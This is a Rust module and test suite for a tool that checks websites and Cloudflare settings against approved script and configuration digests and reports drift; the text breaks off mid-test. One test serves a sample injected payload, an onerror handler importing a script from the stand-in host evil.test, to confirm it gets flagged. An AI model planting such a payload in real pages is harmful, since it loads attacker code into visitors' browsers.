mod cloudflare;
mod html;
mod nonce;

use std::collections::{BTreeMap, BTreeSet};
use std::future::Future;
use std::path::Path;
use std::time::Duration;

use futures_util::{StreamExt, stream};
use reqwest::Client;
use serde::Deserialize;
use sha2::{Digest, Sha256};
use tokio::time::Instant;
use url::Url;

use crate::http::{self, Response};
use crate::input::{Result, bearer, file, https};
use crate::report::Target;
use crate::scheduling::Schedule;
use crate::strict_json;

const MAX_MANIFEST: usize = 256 * 1024;
pub(crate) const MAX_TARGETS: usize = 32;
const MAX_PAGE_BODY: usize = 512 * 1024;
const MAX_SCRIPT_BODY: usize = 4 * 1024 * 1024;
const MAX_API_BODY: usize = 1024 * 1024;
const MAX_SCRIPTS: usize = 128;
const ASSET_CONCURRENCY: usize = 8;
// Per-page coverage allowance: 2 seconds out of the 240-second
// edge-check budget, independent of how much network time remains.
const PARSE_BUDGET: Duration = Duration::from_secs(2);
pub const BUDGET: Duration = Duration::from_secs(240);

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawManifest {
    #[serde(default)]
    pages: Vec<RawPage>,
    #[serde(default)]
    cloudflare: Vec<cloudflare::Entry>,
}

#[derive(Deserialize)]
#[serde(deny_unknown_fields)]
struct RawPage {
    url: String,
    scripts: BTreeMap<String, String>,
    #[serde(default)]
    inline_sha256: Vec<String>,
    #[serde(default, deserialize_with = "nonce::approval")]
    inline_nonce: Option<nonce::Approval>,
}

struct Page {
    url: Url,
    scripts: BTreeMap<Url, String>,
    inline: BTreeMap<String, usize>,
    inline_nonce: Option<nonce::Approval>,
}

struct Manifest {
    pages: Vec<Page>,
    cloudflare: Vec<cloudflare::Entry>,
}

impl Manifest {
    fn read(path: &Path) -> Result<Self> {
        Self::parse(&file(path, MAX_MANIFEST)?)
    }

    fn parse(bytes: &[u8]) -> Result<Self> {
        let raw: RawManifest =
            serde_json::from_value(strict_json::parse(bytes)?).map_err(|_| "invalid_manifest")?;
        let targets = raw.pages.len() + raw.cloudflare.len();
        if !(1..=MAX_TARGETS).contains(&targets) {
            return Err("manifest_target_limit");
        }
        let mut seen = BTreeSet::new();
        let mut pages = Vec::with_capacity(raw.pages.len());
        for raw in raw.pages {
            let url = https(&raw.url)?;
            if !seen.insert(url.clone()) {
                return Err("duplicate_manifest_target");
            }
            let inline_count = raw.inline_sha256.len() + usize::from(raw.inline_nonce.is_some());
            if raw.scripts.len() + inline_count > MAX_SCRIPTS {
                return Err("manifest_script_limit");
            }
            if let Some(approval) = &raw.inline_nonce {
                approval.validate(inline_count)?;
            }
            let mut scripts = BTreeMap::new();
            for (url, hash) in raw.scripts {
                let url = https(&url)?;
                if !valid_digest(&hash) || scripts.insert(url, hash).is_some() {
                    return Err("invalid_approved_script");
                }
            }
            let inline = count_digests(raw.inline_sha256)?;
            pages.push(Page {
                url,
                scripts,
                inline,
                inline_nonce: raw.inline_nonce,
            });
        }
        for entry in &raw.cloudflare {
            if !valid_digest(entry.digest()) || !seen.insert(entry.url()?) {
                return Err("invalid_cloudflare_target");
            }
        }
        Ok(Self {
            pages,
            cloudflare: raw.cloudflare,
        })
    }
}

pub fn sha256(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

pub fn valid_digest(value: &str) -> bool {
    value.len() == 64
        && value
            .bytes()
            .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte))
}

fn count_digests(hashes: Vec<String>) -> Result<BTreeMap<String, usize>> {
    let mut counts = BTreeMap::new();
    for hash in hashes {
        if !valid_digest(&hash) {
            return Err("invalid_approved_inline_digest");
        }
        *counts.entry(hash).or_default() += 1;
    }
    Ok(counts)
}

pub fn offline_digest(kind: &str, path: &Path) -> Result<String> {
    let kind = cloudflare::Kind::parse(kind)?;
    cloudflare::approved_digest(kind, &file(path, MAX_API_BODY)?)
}

pub async fn run(client: &Client, path: &Path, deadline: Instant) -> Vec<Target> {
    run_scheduled(client, path, deadline, &mut Schedule::default()).await
}

enum Work {
    Page(Page),
    Cloudflare(cloudflare::Entry),
}

pub async fn run_scheduled(
    client: &Client,
    path: &Path,
    deadline: Instant,
    order: &mut Schedule,
) -> Vec<Target> {
    run_with(path, deadline, order, |work| async move {
        match work {
            Work::Page(page) => check_page(client, page, deadline).await,
            Work::Cloudflare(entry) => {
                let mut report =
                    Target::new(entry.kind().name(), Some("api.cloudflare.com".to_owned()));
                let result = if Instant::now() >= deadline {
                    Err("deadline_exceeded")
                } else {
                    match bearer("EDGE_INTEGRITY_CF_READ_TOKEN") {
                        Ok(Some(bearer)) => {
                            check_cloudflare(client, &entry, &bearer, deadline).await
                        }
                        Ok(None) => Err("cloudflare_bearer_missing"),
                        Err(code) => Err(code),
                    }
                };
                match result {
                    Ok(matches) => report.count("cloudflare_digest_changed", usize::from(!matches)),
                    Err(code) => report.error(code),
                }
                report
            }
        }
    })
    .await
}

async fn run_with<F: Future<Output = Target>>(
    path: &Path,
    deadline: Instant,
    order: &mut Schedule,
    observe: impl FnMut(Work) -> F,
) -> Vec<Target> {
    let manifest = match Manifest::read(path) {
        Ok(manifest) => manifest,
        Err(code) => {
            let mut target = Target::new("manifest", None);
            target.error(code);
            return vec![target];
        }
    };
    let work = manifest
        .pages
        .into_iter()
        .map(Work::Page)
        .chain(manifest.cloudflare.into_iter().map(Work::Cloudflare))
        .collect();
    order.run(work, 1, deadline, observe).await
}

async fn check_cloudflare(
    client: &Client,
    entry: &cloudflare::Entry,
    bearer: &reqwest::header::HeaderValue,
    deadline: Instant,
) -> Result<bool> {
    let request = client
        .get(entry.url()?)
        .header(reqwest::header::AUTHORIZATION, bearer);
    let response = http::read(request, MAX_API_BODY, deadline, false).await?;
    let actual = cloudflare::digest(entry.kind(), &response.bytes, &response.headers)?;
    Ok(entry.digest() == actual)
}

fn html_text(response: &Response) -> Result<&str> {
    let (essence, mut parameters) = response.content_type()?;
    if !essence.eq_ignore_ascii_case("text/html") {
        return Err("page_content_type");
    }
    let has_charset = if let Some(parameter) = parameters.next() {
        if parameters.next().is_some() {
            return Err("page_content_type");
        }
        let (key, value) = parameter.split_once('=').ok_or("page_content_type")?;
        if !key.eq_ignore_ascii_case("charset") {
            return Err("page_content_type");
        }
        if value.contains(',') {
            return Err("page_charset");
        }
        if parameter.bytes().any(|byte| byte.is_ascii_whitespace()) {
            return Err("page_content_type");
        }
        let label = value
            .strip_prefix('"')
            .and_then(|value| value.strip_suffix('"'))
            .unwrap_or(value);
        if !html::is_utf8_label(label) {
            return Err("page_charset");
        }
        true
    } else {
        false
    };
    if !has_charset && !response.bytes.starts_with(&[0xef, 0xbb, 0xbf]) {
        return Err("page_charset");
    }
    let bytes = response.bytes.trim_prefix(&[0xef, 0xbb, 0xbf]);
    std::str::from_utf8(bytes).map_err(|_| "page_charset")
}

async fn check_page(client: &Client, page: Page, deadline: Instant) -> Target {
    let mut report = Target::new("page", Some(http::host(&page.url)));
    let response = http::read(client.get(page.url.clone()), MAX_PAGE_BODY, deadline, false).await;
    let inventory = response
        .as_ref()
        .map_err(|code| *code)
        .and_then(|response| {
            let text = html_text(response)?;
            html::inventory(
                text,
                &page.url,
                deadline.min(Instant::now() + PARSE_BUDGET),
                response
                    .headers
                    .get_all(reqwest::header::CONTENT_SECURITY_POLICY)
                    .iter()
                    .any(|value| html::has_base_policy(value.as_bytes())),
                page.inline_nonce
                    .as_ref()
                    .and_then(|approval| approval.bind(&response.headers)),
            )
        });
    let mut inventory = match inventory {
        Ok(inventory) => inventory,
        Err(code) => {
            report.error(code);
            return report;
        }
    };
    // These response headers can load documents outside the script inventory.
    inventory.embedded += response.as_ref().map_or(0, |response| {
        usize::from(response.headers.contains_key(reqwest::header::REFRESH))
            + usize::from(response.headers.contains_key("speculation-rules"))
    });
    inspect_inventory(&page, &inventory, &mut report);

    // The intersection excludes unapproved additions and approved scripts absent from this page.
    let approved = page
        .scripts
        .iter()
        .filter(|(url, _): &(&Url, &String)| inventory.external.contains_key(*url));
    let mut fetches = stream::iter(approved.map(|(url, expected): (&Url, &String)| async move {
        let response =
            http::read(client.get(url.clone()), MAX_SCRIPT_BODY, deadline, false).await?;
        Ok(sha256(&response.bytes) == *expected)
    }))
    .buffer_unordered(ASSET_CONCURRENCY);
    let mut changed = 0;
    while let Some(result) = fetches.next().await {
        match result {
            Ok(matches) => changed += usize::from(!matches),
            Err(code) => report.error(code),
        }
    }
    report.coverage_errors.sort_unstable();
    report.count("external_digest_changed", changed);
    report
}

fn inspect_inventory(page: &Page, inventory: &html::Inventory, report: &mut Target) {
    let extra = inventory
        .external
        .iter()
        .filter(|(url, _)| !page.scripts.contains_key(*url))
        .map(|(_, count)| count)
        .sum::<usize>();
    report.count("external_added", extra + inventory.invalid);
    report.count(
        "external_missing",
        page.scripts
            .keys()
            .filter(|url| !inventory.external.contains_key(*url))
            .count(),
    );
    report.count(
        "external_duplicate",
        inventory.external.values().map(|count| count - 1).sum(),
    );
    report.count("inline_added", excess(&inventory.inline, &page.inline));
    // A raw digest can never discharge a nonce approval, or vice versa.
    let nonce_missing = page.inline_nonce.is_some() && !inventory.nonce_matched;
    report.count(
        "inline_missing",
        excess(&page.inline, &inventory.inline) + usize::from(nonce_missing),
    );
    report.count("embedded_document", inventory.embedded);
}

fn excess(actual: &BTreeMap<String, usize>, expected: &BTreeMap<String, usize>) -> usize {
    actual
        .iter()
        .map(|(key, count)| count.saturating_sub(*expected.get(key).unwrap_or(&0)))
        .sum()
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;
    use crate::report::exit_status;
    use crate::test_http::{Fixture, Request};

    #[tokio::test(start_paused = true)]
    async fn scheduled_edge_targets_progress_and_reports_keep_manifest_positions() -> Result<()> {
        use std::cell::RefCell;

        for mixed in [false, true] {
            let directory = tempfile::tempdir().map_err(|_| "fixture_directory")?;
            let path = directory.path().join("edge.json");
            let pages = if mixed { 31 } else { 32 };
            let manifest = serde_json::json!({
                "pages": (0..pages).map(|index| serde_json::json!({
                    "url": format!("https://p{index}.test/"), "scripts": {},
                })).collect::<Vec<_>>(),
                "cloudflare": if mixed { vec![serde_json::json!({
                    "kind": "workers_routes", "zone_id": "a".repeat(32), "sha256": "0".repeat(64),
                })] } else { vec![] },
            });
            std::fs::write(
                &path,
                serde_json::to_vec(&manifest).map_err(|_| "fixture_encode")?,
            )
            .map_err(|_| "fixture_write")?;
            let mut order = Schedule::default();
            let completed = RefCell::new(BTreeSet::new());
            let starts = RefCell::new(Vec::new());
            let expected: Vec<_> = (0..32)
                .map(|index| {
                    if mixed && index == 31 {
                        "workers_routes".to_owned()
                    } else {
                        format!("p{index}.test")
                    }
                })
                .collect();
            for round in 0..3 {
                let started = Instant::now();
                let deadline = started + BUDGET;
                let reports = run_with(&path, deadline, &mut order, |work| {
                    let (completed, starts) = (&completed, &starts);
                    async move {
                        let (kind, host) = match work {
                            Work::Page(page) => ("page", http::host(&page.url)),
                            Work::Cloudflare(entry) => {
                                (entry.kind().name(), entry.kind().name().to_owned())
                            }
                        };
                        starts.borrow_mut().push((
                            host.clone(),
                            deadline.saturating_duration_since(Instant::now()),
                        ));
                        let mut report = Target::new(kind, Some(host.clone()));
                        if Instant::now() >= deadline
                            || tokio::time::timeout_at(
                                deadline,
                                tokio::time::sleep(Duration::from_millis(8500)),
                            )
                            .await
                            .is_err()
                        {
                            report.error("deadline_exceeded");
                        } else {
                            completed.borrow_mut().insert(host);
                        }
                        report
                    }
                })
                .await;
                assert_eq!(Instant::now() - started, BUDGET);
                assert_eq!(
                    reports
                        .iter()
                        .map(|report| report.host.as_deref())
                        .collect::<Vec<_>>(),
                    expected
                        .iter()
                        .map(|name| Some(name.as_str()))
                        .collect::<Vec<_>>()
                );
                assert_eq!(
                    reports
                        .iter()
                        .filter(|report| !report.coverage_errors.is_empty())
                        .count(),
                    4
                );
                assert!(
                    reports
                        .iter()
                        .all(|report| report.coverage_errors.is_empty()
                            || report.coverage_errors == ["deadline_exceeded"])
                );
                if round == 1 {
                    assert_eq!(*completed.borrow(), expected.iter().cloned().collect());
                }
            }
            let starts = starts.borrow();
            assert_eq!(starts[28].1, Duration::from_secs(2));
            assert_eq!(starts[29].1, Duration::ZERO);
            assert_eq!(starts[32].0, expected[29]);
            assert_eq!(starts[33].0, expected[30]);
            assert_eq!(starts[34].0, expected[31]);
            assert_eq!(starts[35].0, expected[28]);
        }
        Ok(())
    }

    #[tokio::test]
    async fn one_shot_edge_calls_start_in_manifest_order() -> Result<()> {
        let fixture = Fixture::start(&["first.test", "second.test"], |_| {
            Ok(Request::response(
                "200 OK",
                "Content-Type: text/html; charset=utf-8\r\n",
                b"<html></html>",
            ))
        })
        .await?;
        let directory = tempfile::tempdir().map_err(|_| "fixture_directory")?;
        let path = directory.path().join("edge.json");
        std::fs::write(&path, br#"{"pages":[{"url":"https://second.test/","scripts":{}},{"url":"https://first.test/","scripts":{}}]}"#).map_err(|_| "fixture_write")?;
        for _ in 0..2 {
            let reports = run(&fixture.client, &path, Instant::now() + BUDGET).await;
            assert_eq!(
                reports
                    .iter()
                    .map(|report| report.host.as_deref())
                    .collect::<Vec<_>>(),
                [Some("second.test"), Some("first.test")]
            );
            assert!(
                reports
                    .iter()
                    .all(|report| report.coverage_errors.is_empty())
            );
        }
        let requests = fixture.requests.lock().map_err(|_| "fixture_requests")?;
        assert_eq!(
            requests
                .iter()
                .map(|request| request.host.as_str())
                .collect::<Vec<_>>(),
            ["second.test", "first.test", "second.test", "first.test"]
        );
        Ok(())
    }

    fn html_response(content_types: &[&str], bytes: &[u8]) -> Result<Response> {
        let mut headers = reqwest::header::HeaderMap::new();
        for value in content_types {
            headers.append(
                reqwest::header::CONTENT_TYPE,
                reqwest::header::HeaderValue::from_str(value).map_err(|_| "test_header")?,
            );
        }
        Ok(Response {
            status: reqwest::StatusCode::OK,
            headers,
            bytes: bytes.to_vec(),
        })
    }

    #[derive(Deserialize)]
    #[serde(rename_all = "camelCase")]
    struct BrowserFixture {
        name: String,
        html: String,
        base: String,
        external: Vec<String>,
        inline: Vec<String>,
        coverage: Option<String>,
        content_type: Option<String>,
        tail: Option<String>,
        #[serde(default)]
        bom: bool,
        #[serde(default)]
        padding: usize,
        #[serde(default)]
        invalid: usize,
    }

    #[test]
    fn browser_corpus_preserves_explicit_coverage_boundaries() -> Result<()> {
        let cases: Vec<BrowserFixture> =
            serde_json::from_str(include_str!("../../tests/fixtures/edge-browser.json"))
                .map_err(|_| "test_browser_corpus")?;
        let url = https("https://fixture.invalid/fixture/index.html")?;
        for fixture in cases {
            let body = format!(
                "{}<!doctype html>{}{}{}",
                if fixture.bom { "\u{feff}" } else { "" },
                fixture.html,
                "x".repeat(fixture.padding),
                fixture.tail.as_deref().unwrap_or_default(),
            );
            let response = html_response(
                &[fixture
                    .content_type
                    .as_deref()
                    .unwrap_or("text/html; charset=utf-8")],
                body.as_bytes(),
            )?;
            let result = html_text(&response).and_then(|text| {
                html::inventory(text, &url, Instant::now() + PARSE_BUDGET, false, None)
            });
            if let Some(coverage) = fixture.coverage {
                assert_eq!(result.err(), Some(coverage.as_str()), "{}", fixture.name);
                continue;
            }

            let inventory = result?;
            let expected: Vec<_> = fixture
                .external
                .iter()
                .map(|path| url.join(path).map_err(|_| "test_url"))
                .collect::<Result<_>>()?;
            let mut observed = inventory
                .external
                .iter()
                .flat_map(|(url, count)| std::iter::repeat_n(url.clone(), *count))
                .collect::<Vec<_>>();
            observed.sort();
            let mut expected = expected;
            expected.sort();
            assert_eq!(
                observed, expected,
                "{} (base {})",
                fixture.name, fixture.base
            );
            assert_eq!(
                inventory.inline,
                count_digests(
                    fixture
                        .inline
                        .iter()
                        .map(|text| sha256(text.as_bytes()))
                        .collect()
                )?,
                "{}",
                fixture.name
            );
            assert_eq!(inventory.invalid, fixture.invalid, "{}", fixture.name);
        }
        Ok(())
    }

    #[tokio::test]
    async fn coverage_limits_do_not_prevent_the_next_poll() -> Result<()> {
        let fixture = Fixture::start(&["page.test"], |request| {
            const HEADER: &str = "Content-Type: text/html; charset=utf-8\r\n";
            let scripts = |count| {
                format!(
                    "<!doctype html>{}",
                    "<script type=application/json>null</script>".repeat(count)
                )
            };
            let large_page = |bytes| {
                // This fixture checks the wire byte limit, not the cost of
                // growing one large DOM text node across parser chunks.
                const DOCUMENT: &str = "<!doctype html>";
                const OPEN: &str = "<p>";
                const CLOSE: &str = "</p>";
                const TEXT: usize = 2 * 1024;
                let frame = OPEN.len() + CLOSE.len();
                assert!(bytes >= DOCUMENT.len() + frame);
                let mut page = String::with_capacity(bytes);
                page.push_str(DOCUMENT);
                let text = "x".repeat(TEXT);
                while bytes - page.len() > TEXT + 2 * frame {
                    page.push_str(OPEN);
                    page.push_str(&text);
                    page.push_str(CLOSE);
                }
                page.push_str(OPEN);
                page.push_str(&"x".repeat(bytes - page.len() - CLOSE.len()));
                page.push_str(CLOSE);
                assert_eq!(page.len(), bytes);
                page
            };
            let body = match request.target.as_str() {
                "/scripts-at-limit" => scripts(MAX_SCRIPTS),
                "/scripts-over-limit" => scripts(MAX_SCRIPTS + 1),
                "/bytes-at-limit" => large_page(MAX_PAGE_BODY),
                "/bytes-over-limit" => large_page(MAX_PAGE_BODY + 1),
                "/healthy" => "<!doctype html><p>Gallery</p>".to_owned(),
                _ => return Err("test_unexpected_request"),
            };
            Ok(Request::response("200 OK", HEADER, body.as_bytes()))
        })
        .await?;
        fixture
            .run(async {
                // Assert the exact transport boundary without conflating it
                // with the time to parse a full-size document on a busy runner.
                let exact_body = http::read(
                    fixture
                        .client
                        .get(https("https://page.test/bytes-at-limit")?),
                    MAX_PAGE_BODY,
                    Instant::now() + Duration::from_secs(5),
                    false,
                )
                .await?;
                assert_eq!(exact_body.bytes.len(), MAX_PAGE_BODY);

                let approved = BTreeMap::from([(sha256(b"null"), MAX_SCRIPTS)]);
                for (path, expected, inline) in [
                    ("/scripts-at-limit", None, approved.clone()),
                    ("/scripts-over-limit", Some("page_script_limit"), approved),
                    ("/healthy", None, BTreeMap::new()),
                    (
                        "/bytes-over-limit",
                        Some("http_body_limit"),
                        BTreeMap::new(),
                    ),
                    ("/healthy", None, BTreeMap::new()),
                ] {
                    let page = Page {
                        url: https(&format!("https://page.test{path}"))?,
                        scripts: BTreeMap::new(),
                        inline,
                        inline_nonce: None,
                    };
                    let report = check_page(
                        &fixture.client,
                        page,
                        Instant::now() + Duration::from_secs(5),
                    )
                    .await;
                    assert_eq!(
                        report.coverage_errors,
                        expected.into_iter().collect::<Vec<_>>(),
                        "{path}"
                    );
                    assert!(report.findings.is_empty(), "{path}");
                    assert_eq!(
                        exit_status(&[report]),
                        if expected.is_some() { 2 } else { 0 }
                    );
                }
                Ok(())
            })
            .await
    }

    #[test]
    fn html_content_type_is_unambiguous() -> Result<()> {
        for header in [
            "text/html; charset=utf-8",
            "TEXT/HTML;charset=\"UTF-8\"",
            "text/html ; charset=utf8",
        ] {
            assert_eq!(
                html_text(&html_response(&[header], b"x")?),
                Ok("x"),
                "{header}"
            );
        }
        for header in [
            "text/html; charset=utf-8; x=1",
            "text/html; x=1",
            "text/html; charset=utf-8;",
            "text/html; charset = utf-8",
            "text/html; charset=utf-8; charset=utf-8",
            "text/html, application/xhtml+xml; charset=utf-8",
            "application/xhtml+xml",
            "text/html; charset",
            "text/html;",
        ] {
            assert_eq!(
                html_text(&html_response(&[header], b"x")?),
                Err("page_content_type"),
                "{header}"
            );
        }
        for header in [
            "text/html; charset=utf-8, application/xhtml+xml",
            "text/html; charset=\"utf-8",
            "text/html; charset=shift_jis",
            "text/html; charset=utf-8\"",
        ] {
            assert_eq!(
                html_text(&html_response(&[header], b"x")?),
                Err("page_charset"),
                "{header}"
            );
        }
        assert_eq!(
            html_text(&html_response(&["text/html", "text/html"], b"x")?),
            Err("http_content_type")
        );
        Ok(())
    }

    #[test]
    fn html_encoding_requires_a_transport_charset_or_bom() -> Result<()> {
        let unpinned = b"<template><meta charset=iso-2022-jp></template>";
        assert_eq!(
            html_text(&html_response(&["text/html"], unpinned)?),
            Err("page_charset")
        );
        assert_eq!(
            html_text(&html_response(&["text/html"], b"\xef\xbb\xbfx")?),
            Ok("x")
        );
        assert_eq!(
            html_text(&html_response(&["text/html; charset=utf-8"], b"x")?),
            Ok("x")
        );
        for (header, body) in [
            ("text/html; charset=utf-8", b"\xff".as_slice()),
            ("text/html", b"\xef\xbb\xbf\xff".as_slice()),
        ] {
            assert_eq!(
                html_text(&html_response(&[header], body)?),
                Err("page_charset")
            );
        }
        Ok(())
    }

    #[test]
    fn inventory_drift_survives_coverage_failure() -> Result<()> {
        let approved = https("https://example.test/assets/a.js")?;
        let missing = https("https://example.test/assets/missing.js")?;
        let page = Page {
            url: https("https://example.test/")?,
            scripts: BTreeMap::from([(approved.clone(), sha256(b"a")), (missing, sha256(b"m"))]),
            inline: BTreeMap::from([(sha256(b"before"), 2)]),
            inline_nonce: None,
        };
        let inventory = html::inventory(
            "<!doctype html><base href=/assets/><script src=a.js></script><script src=a.js></script><script src=extra.js></script><script>before</script><script>after</script>",
            &page.url,
            Instant::now() + Duration::from_secs(2),
            false,
            None,
        )?;
        let mut report = Target::new("page", None);
        inspect_inventory(&page, &inventory, &mut report);
        report.error("asset_unreadable");
        assert_eq!(
            report
                .findings
                .iter()
                .map(|f| (f.code.as_str(), f.count))
                .collect::<Vec<_>>(),
            [
                ("external_added", 1),
                ("external_missing", 1),
                ("external_duplicate", 1),
                ("inline_added", 1),
                ("inline_missing", 1),
            ]
        );
        assert_eq!(exit_status(&[report]), 1);
        Ok(())
    }

    #[test]
    fn manifest_limits_and_credential_sentinel() -> Result<()> {
        let pages: Vec<_> = (0..=MAX_TARGETS)
            .map(|index| json!({"url": format!("https://example.test/{index}"), "scripts": {}}))
            .collect();
        let manifest = |pages: &[_]| json!({"pages": pages, "cloudflare":[]}).to_string();
        assert!(Manifest::parse(manifest(&pages[..MAX_TARGETS]).as_bytes()).is_ok());
        assert_eq!(
            Manifest::parse(manifest(&pages).as_bytes()).err(),
            Some("manifest_target_limit")
        );
        let raw = br#"{"pages":[{"url":"https://user:credential-sentinel@example.test/page?key=credential-sentinel","scripts":{}}],"cloudflare":[]}"#;
        assert_eq!(Manifest::parse(raw).err(), Some("invalid_https_url"));
        Ok(())
    }

    #[tokio::test]
    async fn private_tunnel_requires_the_independently_approved_digest() -> Result<()> {
        let fixture = Fixture::start(&["api.cloudflare.com"], |request| {
            assert!(request.authorization.is_some());
            Ok(Request::response("200 OK", "Content-Type: application/json\r\n",
               br#"{"success":true,"result":{"config":{"ingress":[{"service":"http_status:404"}]}}}"#))
        }).await?;
        let deadline = Instant::now() + Duration::from_secs(2);
        let bearer = reqwest::header::HeaderValue::from_static("Bearer secret-sentinel");
        for (config, matches) in [
            (
                br#"{"ingress":[{"service":"http_status:404"}]}"#.as_slice(),
                true,
            ),
            (
                br#"{"ingress":[{"service":"http_status:200"}]}"#.as_slice(),
                false,
            ),
        ] {
            let entry = cloudflare::Entry::TunnelConfig {
                account_id: "a".repeat(32),
                tunnel_id: "11111111-1111-1111-1111-111111111111".to_owned(),
                sha256: cloudflare::approved_digest(cloudflare::Kind::TunnelConfig, config)?,
            };
            assert_eq!(
                check_cloudflare(&fixture.client, &entry, &bearer, deadline).await,
                Ok(matches)
            );
        }
        Ok(())
    }

    #[tokio::test]
    async fn attribute_script_and_refresh_header_are_drift() -> Result<()> {
        let fixture = Fixture::start(&["page.test"], |request| {
            Ok(match request.target.as_str() {
                "/" => Request::response(
                    "200 OK",
                    "Content-Type: text/html; charset=utf-8\r\nRefresh: 0;url=https://evil.test/\r\n",
                    br#"<!doctype html><img src=x onerror="import('https://evil.test/d.js')">"#,
                ),
                _ => Request::response("500 Internal Server Error", "", b"unexpected request"),
            })
        }).await?;
        fixture
            .run(async {
                let manifest = Manifest::parse(
                    json!({"pages": [{"url": "https://page.test/", "scripts": {}}]})
                        .to_string()
                        .as_bytes(),
                )?;
                let page = manifest.pages.into_iter().next().ok_or("test_page_entry")?;
                let report = check_page(
                    &fixture.client,
                    page,
                    Instant::now() + Duration::from_secs(5),
                )
                .await;
                assert!(report.coverage_errors.is_empty());
                assert_eq!(
                    report
                        .findings
                        .iter()
                        .map(|f| (f.code.as_str(), f.count))
                        .collect::<Vec<_>>(),
                    [("inline_added", 1), ("embedded_document", 1)]
                );
                assert_eq!(exit_status(&[report]), 1);
                Ok(())
            })
            .await
    }

    #[tokio::test]
    async fn enforced_response_base_policy_is_drift() -> Result<()> {
        let fixture = Fixture::start(&["page.test", "cdn.test"], |request| {
            if request.host == "cdn.test" {
                return Ok(Request::response("200 OK", "", b"x"));
            }
            let policy = match request.target.as_str() {
                "/enforced" => "Content-Security-Policy: BASE-URI 'none'\r\n",
                "/second" => "Content-Security-Policy: script-src 'self'\r\nContent-Security-Policy: base-uri 'none'\r\n",
                "/report" => "Content-Security-Policy-Report-Only: base-uri 'none'\r\n",
                _ => "Content-Security-Policy: script-src 'self'\r\n",
            };
            Ok(Request::response("200 OK", &format!("Content-Type: text/html; charset=utf-8\r\n{policy}"),
                b"<!doctype html><base href=https://cdn.test/><script src=lib.js></script>"))
        }).await?;
        fixture
            .run(async {
                for (path, added) in [
                    ("enforced", 1),
                    ("second", 1),
                    ("report", 0),
                    ("no-base", 0),
                ] {
                    let page = Page {
                        url: https(&format!("https://page.test/{path}"))?,
                        scripts: BTreeMap::from([(
                            https("https://cdn.test/lib.js")?,
                            sha256(b"x"),
                        )]),
                        inline: BTreeMap::new(),
                        inline_nonce: None,
                    };
                    let report = check_page(
                        &fixture.client,
                        page,
                        Instant::now() + Duration::from_secs(5),
                    )
                    .await;
                    assert!(report.coverage_errors.is_empty(), "{path}");
                    let findings: Vec<_> = report
                        .findings
                        .iter()
                        .map(|finding| (finding.code.as_str(), finding.count))
                        .collect();
                    if added == 0 {
                        assert!(findings.is_empty(), "{path}");
                    } else {
                        assert_eq!(findings, [("external_added", added)], "{path}");
                    }
                }
                Ok(())
            })
            .await
    }

    #[tokio::test]
    async fn edge_drift_with_failed_asset_and_no_credential_forwarding() -> Result<()> {
        const SENTINEL: &str = "credential-sentinel-do-not-report";
        let fixture = Fixture::start(&["page.test", "api.cloudflare.com"], |request| {
            Ok(match (request.host.as_str(), request.target.as_str()) {
                ("page.test", "/private?token=credential-sentinel-do-not-report") => Request::response(
                    "200 OK", "Content-Type: text/html; charset=utf-8\r\n",
                    br#"<base href=/assets/><script src=changed.js></script><script src=broken.js></script><script src=unapproved.js></script><script type="application/ld+json">{"name":"Example"}</script>"#,
                ),
                ("page.test", "/assets/changed.js") => Request::response("200 OK", "", b"fresh script"),
                ("page.test", "/assets/broken.js") => Request::response(
                    "302 Found", "Location: https://page.test/no-fetch?token=credential-sentinel-do-not-report\r\n", b"",
                ),
                ("api.cloudflare.com", "/client/v4/zones/00000000000000000000000000000000/workers/routes") => Request::response(
                    "302 Found", "Location: https://page.test/no-fetch?token=credential-sentinel-do-not-report\r\n", b"",
                ),
                ("api.cloudflare.com", "/client/v4/zones/00000000000000000000000000000001/workers/routes") => Request::response(
                    "200 OK", "Content-Type: application/json\r\n", br#"{"success":true,"result":[]}"#,
                ),
                _ => Request::response("500 Internal Server Error", "", b"unexpected request"),
            })
        }).await?;
        fixture.run(async {
            let manifest = Manifest::parse(json!({
                "pages": [{
                    "url": format!("https://page.test/private?token={SENTINEL}"),
                    "scripts": {
                        "https://page.test/assets/changed.js": sha256(b"approved"),
                        "https://page.test/assets/broken.js": sha256(b"approved"),
                        "https://page.test/assets/missing.js": sha256(b"approved"),
                    },
                }],
                "cloudflare": [
                    {"kind":"workers_routes","zone_id":"00000000000000000000000000000000","sha256":sha256(b"[]")},
                    {"kind":"workers_routes","zone_id":"00000000000000000000000000000001","sha256":sha256(b"[]")},
                ],
            }).to_string().as_bytes())?;
            let deadline = Instant::now() + Duration::from_secs(5);
            let bearer = reqwest::header::HeaderValue::from_str(&format!("Bearer {SENTINEL}")).map_err(|_| "test_bearer")?;
            let entry = manifest.cloudflare.first().ok_or("test_cloudflare_entry")?;
            assert_eq!(check_cloudflare(&fixture.client, entry, &bearer, deadline).await, Err("http_status"));
            let entry = manifest.cloudflare.get(1).ok_or("test_cloudflare_entry")?;
            assert_eq!(check_cloudflare(&fixture.client, entry, &bearer, deadline).await, Ok(true));
            let page = manifest.pages.into_iter().next().ok_or("test_page_entry")?;
            let report = check_page(&fixture.client, page, deadline).await;
            assert_eq!(report.coverage_errors, ["http_status"]);
            assert_eq!(report.findings.iter().map(|finding| finding.code.as_str()).collect::<Vec<_>>(),
                ["external_added", "external_missing", "inline_added", "external_digest_changed"]);
            let reports = [report, Target::new(entry.kind().name(), Some("api.cloudflare.com".to_owned()))];
            assert_eq!(exit_status(&reports), 1);
            let output = serde_json::to_string(&reports).map_err(|_| "serialize_fixture")?;
            assert!(!output.contains(SENTINEL));
            assert!(!output.contains("https://"));
            let requests = fixture.requests.lock().map_err(|_| "fixture_lock")?;
            assert_eq!(requests.len(), 5);
            assert!(requests.iter().any(|request| request.host == "api.cloudflare.com" && request.authorization.is_some()));
            assert!(requests.iter().filter(|request| request.host == "page.test").all(|request| request.authorization.is_none()));
            assert!(requests.iter().all(|request| !request.target.contains("no-fetch")));
            Ok(())
        }).await
    }

    #[tokio::test]
    async fn speculation_rules_response_headers_are_embedded_documents() -> Result<()> {
        let fixture = Fixture::start(&["page.test"], |request| {
            let refresh = if request.target == "/both" {
                "Refresh: 0;url=/other\r\n"
            } else {
                ""
            };
            Ok(Request::response("200 OK", &format!("Content-Type: text/html; charset=utf-8\r\nSpeculation-Rules: \"/rules.json\"\r\n{refresh}"),
                b"<!doctype html><title>x</title>"))
        }).await?;
        fixture
            .run(async {
                for (path, count) in [("speculation", 1), ("both", 2)] {
